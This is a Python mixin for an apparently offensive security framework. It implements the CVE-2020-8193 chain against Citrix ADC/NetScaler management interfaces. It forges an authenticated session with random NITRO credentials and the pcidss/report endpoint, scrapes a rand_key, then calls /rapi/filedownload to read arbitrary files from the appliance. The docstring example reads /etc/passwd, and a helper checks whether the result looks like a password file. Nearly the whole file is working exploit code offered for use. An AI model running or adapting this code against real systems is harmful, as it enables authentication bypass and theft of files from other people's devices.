#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Citrix ADC / NetScaler management UI HTTP mixin."""

from __future__ import annotations

import re
import secrets
from typing import Any
from urllib.parse import quote

from lib.protocols.http.http_client import Http_client


class Citrix_adc(Http_client):
    """
    Mixin for Citrix ADC management endpoints (NITRO, menu, rapi).

    Example::

        class Module(Auxiliary, Citrix_adc):
            def run(self):
                rand = self.citrix_bootstrap_file_download()
                r = self.citrix_file_download(rand, "/etc/passwd")
    """

    RAND_KEY_RE = re.compile(r'var\s+rand\s*=\s*"([^"]+)"', re.IGNORECASE)

    PCIDSS_REPORT_PARAMS = {
        "type": "allprofiles",
        "sid": "loginchallengeresponse1requestbody",
        "username": "nsroot",
        "set": "1",
    }
    PCIDSS_REPORT_BODY = "<appfwprofile><login></login></appfwprofile>"
    RAPI_FILEDOWNLOAD_BODY = "<clipermission></clipermission>"

    MENU_SS_PARAMS = {
        "sid": "nsroot",
        "username": "nsroot",
        "force_setup": "1",
    }

    @staticmethod
    def citrix_join_path(base: str, path: str) -> str:
        prefix = (base or "").rstrip("/")
        suffix = path if path.startswith("/") else f"/{path}"
        return f"{prefix}{suffix}" if prefix else suffix

    def citrix_base_path(self) -> str:
        return (self.path or "").rstrip("/")

    @classmethod
    def citrix_nitro_headers(cls, *, rand_key: str | None = None) -> dict[str, str]:
        headers = {
            "Content-Type": "application/xml",
            "X-NITRO-USER": secrets.token_hex(4),
            "X-NITRO-PASS": secrets.token_hex(4),
        }
        if rand_key:
            headers["rand_key"] = rand_key
        return headers

    def _citrix_has_sessid(self, response: Any) -> bool:
        cookies = getattr(response, "cookies", None) or {}
        if hasattr(cookies, "get") and cookies.get("SESSID"):
            return True
        if self.session.cookies.get("SESSID"):
            return True
        return "SESSID" in str(cookies)

    def citrix_create_pcidss_session(self, base: str | None = None) -> bool:
        root = self.citrix_base_path() if base is None else (base or "").rstrip("/")
        r = self.http_request(
            "POST",
            self.citrix_join_path(root, "/pcidss/report"),
            params=self.PCIDSS_REPORT_PARAMS,
            headers=self.citrix_nitro_headers(),
            data=self.PCIDSS_REPORT_BODY,
            allow_redirects=False,
        )
        return bool(r and self._citrix_has_sessid(r))

    def citrix_fix_menu_session(self, base: str | None = None) -> None:
        root = self.citrix_base_path() if base is None else (base or "").rstrip("/")
        self.http_request(
            "GET",
            self.citrix_join_path(root, "/menu/ss"),
            params=self.MENU_SS_PARAMS,
            allow_redirects=True,
        )

    def citrix_fetch_rand_key(self, base: str | None = None) -> str | None:
        root = self.citrix_base_path() if base is None else (base or "").rstrip("/")
        r = self.http_request(
            "GET",
            self.citrix_join_path(root, "/menu/stc"),
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            return None
        match = self.RAND_KEY_RE.search(r.text or "")
        return match.group(1) if match else None

    def citrix_bootstrap_file_download(self, base: str | None = None) -> str | None:
        """Forge session and return ``rand_key`` for /rapi/filedownload (CVE-2020-8193 chain)."""
        if not self.citrix_create_pcidss_session(base):
            return None
        self.citrix_fix_menu_session(base)
        rand = self.citrix_fetch_rand_key(base)
        if not rand:
            return None
        self.citrix_create_pcidss_session(base)
        return rand

    @classmethod
    def citrix_is_file_download(cls, response: Any) -> bool:
        if not response or int(getattr(response, "status_code", 0) or 0) != 406:
            return False
        headers = getattr(response, "headers", None) or {}
        if headers.get("Accept-Ranges") != "bytes":
            return False
        if headers.get("Pragma") != "private":
            return False
        return "Content-Disposition" in headers

    def citrix_normalize_remote_path(self, remote_path: str) -> str:
        path = (remote_path or "").strip() or "/"
        return path if path.startswith("/") else f"/{path}"

    def citrix_file_download(
        self,
        rand_key: str,
        remote_path: str,
        base: str | None = None,
    ) -> Any:
        root = self.citrix_base_path() if base is None else (base or "").rstrip("/")
        path = self.citrix_normalize_remote_path(remote_path)
        encoded = quote(path, safe="")
        return self.http_request(
            "POST",
            self.citrix_join_path(root, "/rapi/filedownload"),
            params={"filter": f"path:{encoded}"},
            headers=self.citrix_nitro_headers(rand_key=rand_key),
            data=self.RAPI_FILEDOWNLOAD_BODY,
            allow_redirects=False,
        )

    @classmethod
    def citrix_body_looks_like_passwd(cls, body: bytes | str) -> bool:
        if isinstance(body, bytes):
            text = body.decode("utf-8", errors="replace")
        else:
            text = body or ""
        return ("root:" in text and "nsroot:" in text) or bool(
            re.search(r"root:[^:\n]+:0:0:", text)
        )